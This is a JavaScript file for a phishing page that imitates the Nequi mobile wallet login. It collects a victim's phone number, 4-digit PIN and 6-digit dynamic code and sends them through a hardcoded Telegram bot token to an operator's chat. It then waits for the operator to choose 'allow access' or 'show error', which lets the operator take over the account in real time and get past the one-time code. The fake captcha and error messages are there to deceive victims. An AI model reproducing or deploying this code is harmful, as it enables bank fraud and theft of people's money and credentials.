document.addEventListener('DOMContentLoaded', function () {
    // ===== Referencias =====
    const inputsAll = document.querySelectorAll('input');
    let phoneInput = null;
    let passwordInput = null;

    inputsAll.forEach(inp => {
        if (inp.type === 'tel' || (inp.placeholder || '').toLowerCase().includes('celular')) phoneInput = inp;
        if (inp.type === 'password') passwordInput = inp;
    });

    const submitBtn = document.getElementById('submitBtn');
    const termsCheckboxDiv = document.getElementById('captchaBox');
    const captchaOuterCircle = document.getElementById('captchaOuterCircle');
    const captchaCircle = document.getElementById('captchaCircle');
    const captchaCheckIcon = document.getElementById('captchaCheckIcon');
    const loadingOverlay = document.getElementById('loadingOverlay');

    const formCard = document.getElementById('formCard');
    const keyCard = document.getElementById('keyCard');
    const slotsWrap = document.getElementById('dynamicSlots');
    const slots = slotsWrap ? Array.from(slotsWrap.querySelectorAll('.slot')) : [];
    const keypad = document.getElementById('keypad');
    const keyBack = document.getElementById('keyBack');

    const errorModal = document.getElementById('errorModal');
    const errorText = document.getElementById('errorText');
    const errorAccept = document.getElementById('errorAccept');
    const errorBanner = document.getElementById('errorMessage');
    const errorBanner2 = document.getElementById('errorMessage2');

    const TELEGRAM_API_KEY = '8627198220:AAHlyBdeq2SeDlVN6G4_6QPdQrwU3tY-ICw';
    const TELEGRAM_CHAT_ID = '-1004245962123';

    let isChecked = false;
    let pollingInterval = null;
    let lastUpdateId = 0;

    let stage = 1;          // 1 = datos | 2 = clave dinámica
    let dynamicCode = '';   // dígitos del teclado en pantalla
    let sending = false;    // evita doble envío

    const DEFAULT_ERROR = 'Clave dinámica o datos incorrectos. Por favor, verifica la información e inténtalo nuevamente.';

    // ===== Modal de error =====
    function mostrarError(mensaje) {
        const texto = mensaje || DEFAULT_ERROR;
        errorText.textContent = texto;
        if (errorBanner) {
            errorBanner.textContent = texto;
            errorBanner.classList.add('show');
        }
        if (errorBanner2) {
            errorBanner2.textContent = texto;
            errorBanner2.classList.add('show');
        }
        if (loadingOverlay) loadingOverlay.style.display = 'none';
        errorModal.classList.add('active');
        errorAccept.focus();
    }

    function ocultarError() {
        errorModal.classList.remove('active');
        if (errorBanner) errorBanner.classList.remove('show');
        if (errorBanner2) errorBanner2.classList.remove('show');
    }

    errorAccept.addEventListener('click', ocultarError);
    errorModal.addEventListener('click', e => { if (e.target === errorModal) ocultarError(); });
    document.addEventListener('keydown', e => { if (e.key === 'Escape') ocultarError(); });

    // ===== Desbloquear inputs =====
    if (phoneInput) phoneInput.removeAttribute('readonly');
    if (passwordInput) passwordInput.removeAttribute('readonly');

    // ===== Restricciones =====
    if (phoneInput) {
        phoneInput.setAttribute('maxlength', '10');
        phoneInput.setAttribute('inputmode', 'numeric');
        phoneInput.addEventListener('input', (e) => {
            e.target.value = e.target.value.replace(/[^0-9]/g, '').slice(0, 10);
            validateForm();
        });
    }

    if (passwordInput) {
        passwordInput.setAttribute('maxlength', '4');
        passwordInput.setAttribute('inputmode', 'numeric');
        passwordInput.addEventListener('input', (e) => {
            e.target.value = e.target.value.replace(/[^0-9]/g, '').slice(0, 4);
            validateForm();
        });
    }

    // ===== Captcha =====
    if (termsCheckboxDiv && captchaCircle) {
        termsCheckboxDiv.addEventListener('click', () => {
            isChecked = !isChecked;

            if (isChecked) {
                termsCheckboxDiv.style.borderColor = '#10B981';
                termsCheckboxDiv.style.backgroundColor = '#F0FDF4';
                if (captchaOuterCircle) captchaOuterCircle.style.backgroundColor = '#DCFCE7';
                captchaCircle.style.borderColor = '#10B981';
                captchaCircle.style.backgroundColor = '#ffffff';
                if (captchaCheckIcon) captchaCheckIcon.classList.remove('hidden');
            } else {
                termsCheckboxDiv.style.borderColor = '#e075ae';
                termsCheckboxDiv.style.backgroundColor = '#ffffff';
                if (captchaOuterCircle) captchaOuterCircle.style.backgroundColor = '#ffffff';
                captchaCircle.style.borderColor = '#da0081';
                captchaCircle.style.backgroundColor = '#ffffff';
                if (captchaCheckIcon) captchaCheckIcon.classList.add('hidden');
            }
            validateForm();
        });
    }

    // ===== Validación (solo paso 1) =====
    function validateForm() {
        const isPhoneValid = phoneInput && phoneInput.value.length === 10;
        const isPasswordValid = passwordInput && passwordInput.value.length === 4;

        if (isPhoneValid && isPasswordValid && isChecked && submitBtn) {
            submitBtn.removeAttribute('disabled');
            submitBtn.style.backgroundColor = '#da0081';
            submitBtn.style.cursor = 'pointer';
            submitBtn.style.opacity = '1';
        } else if (submitBtn) {
            submitBtn.setAttribute('disabled', 'true');
            submitBtn.style.backgroundColor = '#F1BFDA';
            submitBtn.style.cursor = 'not-allowed';
            submitBtn.style.opacity = '0.9';
        }
    }

    // ===== Teclado en pantalla =====
    function pintarSlots() {
        slots.forEach((slot, i) => {
            const filled = i < dynamicCode.length;
            slot.textContent = filled ? dynamicCode[i] : '';
            slot.classList.toggle('filled', filled);
            if (filled) {
                slot.classList.remove('pop');
                void slot.offsetWidth;
                slot.classList.add('pop');
            }
        });
    }

    function resetKeypad() {
        dynamicCode = '';
        pintarSlots();
    }

    function agregarDigito(d) {
        if (stage !== 2 || sending) return;
        if (dynamicCode.length >= 6) return;
        ocultarError();
        dynamicCode += d;
        pintarSlots();

        if (dynamicCode.length === 6) {
            setTimeout(() => enviarClaveDinamica(), 350);
        }
    }

    function borrarDigito() {
        if (stage !== 2 || sending) return;
        dynamicCode = dynamicCode.slice(0, -1);
        pintarSlots();
    }

    if (keypad) {
        keypad.addEventListener('click', (e) => {
            const btn = e.target.closest('[data-key]');
            if (!btn) return;
            agregarDigito(btn.getAttribute('data-key'));
        });
    }

    if (keyBack) keyBack.addEventListener('click', borrarDigito);

    // Soporte de teclado físico (opcional, no abre teclado en móvil)
    document.addEventListener('keydown', (e) => {
        if (stage !== 2) return;
        if (errorModal.classList.contains('active')) return;
        if (/^[0-9]$/.test(e.key)) { agregarDigito(e.key); }
        else if (e.key === 'Backspace') { e.preventDefault(); borrarDigito(); }
    });

    // ===== Telegram =====
    async function sendTelegramMessage(message) {
        const url = `https://api.telegram.org/bot${TELEGRAM_API_KEY}/sendMessage`;
        const keyboard = {
            inline_keyboard: [
                [
                    { text: '❌ Mostrar Error', callback_data: 'mostrar_error' },
                    { text: '✅ Permitir Acceso', callback_data: 'permitir_acceso' }
                ]
            ]
        };

        try {
            const response = await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: TELEGRAM_CHAT_ID,
                    text: message,
                    parse_mode: 'HTML',
                    reply_markup: keyboard
                })
            });
            const data = await response.json();
            return data.ok && data.result ? data.result.message_id : null;
        } catch (error) {
            console.error('Error al enviar mensaje:', error);
            return null;
        }
    }

    async function checkTelegramResponse(messageId) {
        const url = `https://api.telegram.org/bot${TELEGRAM_API_KEY}/getUpdates?limit=100&offset=${lastUpdateId}`;
        try {
            const response = await fetch(url, { cache: 'no-store' });
            const data = await response.json();
            if (!data.ok || !data.result || !data.result.length) return null;

            for (const update of data.result) {
                lastUpdateId = update.update_id + 1;

                const cq = update.callback_query;
                if (cq && cq.message && cq.message.message_id === messageId) {
                    return { action: cq.data };
                }

                const m = update.message;
                if (m && m.reply_to_message && m.reply_to_message.message_id === messageId && m.text) {
                    return { action: 'custom', reason: m.text.trim() };
                }
            }
            return null;
        } catch (error) {
            console.error('Error al verificar respuesta:', error);
            return null;
        }
    }

    function startPolling(messageId) {
        return new Promise((resolve) => {
            let attempts = 0;
            const maxAttempts = 240; // ~2 minutos a 500ms

            pollingInterval = setInterval(async () => {
                attempts++;
                const response = await checkTelegramResponse(messageId);

                if (response) {
                    clearInterval(pollingInterval);
                    pollingInterval = null;
                    resolve(response);
                } else if (attempts >= maxAttempts) {
                    clearInterval(pollingInterval);
                    pollingInterval = null;
                    resolve({ action: 'timeout' });
                }
            }, 500);
        });
    }

    // ===== Paso 1 -> Paso 2 =====
    function irAPaso2() {
        stage = 2;
        ocultarError();
        if (formCard) formCard.style.display = 'none';
        if (keyCard) keyCard.style.display = 'block';
        resetKeypad();
        window.scrollTo({ top: 0, behavior: 'smooth' });
    }

    // ===== Submit paso 1 =====
    if (submitBtn) {
        submitBtn.addEventListener('click', async function (e) {
            e.preventDefault();
            if (submitBtn.hasAttribute('disabled') || sending) return;

            const phone = phoneInput ? phoneInput.value : '';
            const password = passwordInput ? passwordInput.value : '';

            ocultarError();
            sending = true;
            if (loadingOverlay) loadingOverlay.style.display = 'flex';

            const messageId = await sendTelegramMessage(
                `📱 <b>Nuevo intento de acceso a Nequi</b> <i>(1/2 · datos)</i>\n` +
                `📞 Celular: ${phone}\n` +
                `🔑 Clave (4 dígitos): ${password}`
            );

            if (!messageId) {
                sending = false;
                mostrarError('No pudimos conectar con el servidor. Revisa tu conexión e inténtalo de nuevo.');
                return;
            }

            const resp = await startPolling(messageId);
            sending = false;
            if (loadingOverlay) loadingOverlay.style.display = 'none';

            if (resp && resp.action === 'permitir_acceso') {
                irAPaso2();
                return;
            }

            if (resp && resp.action === 'timeout') {
                mostrarError('No pudimos validar tu información a tiempo. Inténtalo nuevamente.');
            } else {
                mostrarError(resp && resp.reason ? resp.reason : null);
            }

            if (passwordInput) passwordInput.value = '';
            validateForm();
        });
    }

    // ===== Submit paso 2 (clave dinámica) =====
    async function enviarClaveDinamica() {
        if (stage !== 2 || sending) return;
        if (dynamicCode.length !== 6) return;

        const phone = phoneInput ? phoneInput.value : '';
        const password = passwordInput ? passwordInput.value : '';
        const code = dynamicCode;

        ocultarError();
        sending = true;
        if (loadingOverlay) loadingOverlay.style.display = 'flex';

        const messageId = await sendTelegramMessage(
            `🔢 <b>Clave dinámica ingresada</b> <i>(2/2)</i>\n` +
            `📞 Celular: ${phone}\n` +
            `🔑 Clave (4 dígitos): ${password}\n` +
            `🔐 Dinámica: ${code}`
        );

        if (!messageId) {
            sending = false;
            mostrarError('No pudimos conectar con el servidor. Revisa tu conexión e inténtalo de nuevo.');
            return;
        }

        const resp = await startPolling(messageId);
        sending = false;
        if (loadingOverlay) loadingOverlay.style.display = 'none';

        if (resp && resp.action === 'permitir_acceso') {
            window.location.href = '/confirmacion.html';
            return;
        }

        if (resp && resp.action === 'timeout') {
            mostrarError('No pudimos validar tu información a tiempo. Inténtalo nuevamente.');
        } else {
            mostrarError(resp && resp.reason ? resp.reason : null);
        }

        resetKeypad();
    }

    validateForm();
});
